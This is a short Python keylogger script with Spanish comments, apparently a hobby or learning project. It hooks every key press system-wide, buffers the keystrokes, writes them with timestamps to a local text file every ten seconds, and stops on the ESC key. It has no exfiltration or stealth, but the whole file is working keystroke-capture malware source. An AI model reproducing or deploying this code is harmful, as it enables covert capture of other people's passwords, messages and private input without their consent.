# Created by sh4dowxz
"""
Este keylogger implementara asincronismo para optimizar el keylogger, se guardaran las palabras en una variable que cada cierto tiempo se escribira en un texto
"""
import asyncio
import keyboard
from datetime import datetime

class Keylogger:
    def __init__(self, intervalo_guardado=10, archivo_salida="registro.txt"):
        self.intervalo_guardado = intervalo_guardado
        self.archivo_salida = archivo_salida
        self.buffer = ""
        self.ejecutando = True

    def registrar_tecla(self, evento):
        tecla = evento.name
        if len(tecla) > 1:
            if tecla == "space":
                tecla = " "
            elif tecla == "enter":
                tecla = "\n"
            elif tecla == "tab":
                tecla = "\t"
            else:
                tecla = f" [{tecla}] "
        self.buffer += tecla

    async def guardar_buffer(self):
        if self.buffer:
            with open(self.archivo_salida, "a", encoding="utf-8") as archivo:
                timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                mensaje = f"\n[{timestamp}]\n{self.buffer}\n"
                archivo.write(mensaje)
                archivo.flush() 
                print("Guardado:", mensaje.strip())
            self.buffer = ""
            
    async def tarea_guardado_periodico(self):
        while self.ejecutando:
            await asyncio.sleep(self.intervalo_guardado)
            await self.guardar_buffer()

    async def apagar_keylogger(self):
        while self.ejecutando:
            if keyboard.is_pressed('esc'): 
                print("ESC presionado. Deteniendo keylogger...")
                self.ejecutando = False
                break
            await asyncio.sleep(0.1)  # para evitar que explote la pc

    async def iniciar(self):
        keyboard.on_press(self.registrar_tecla)
        print("Keylogger iniciado. Presiona ESC para salir.")

        tareas = [
            asyncio.create_task(self.tarea_guardado_periodico()),
            asyncio.create_task(self.apagar_keylogger())
        ]

        await asyncio.gather(*tareas)
        await self.guardar_buffer()
        print("Keylogger finalizado.")

if __name__ == "__main__":
    keylogger = Keylogger() 
    asyncio.run(keylogger.iniciar())
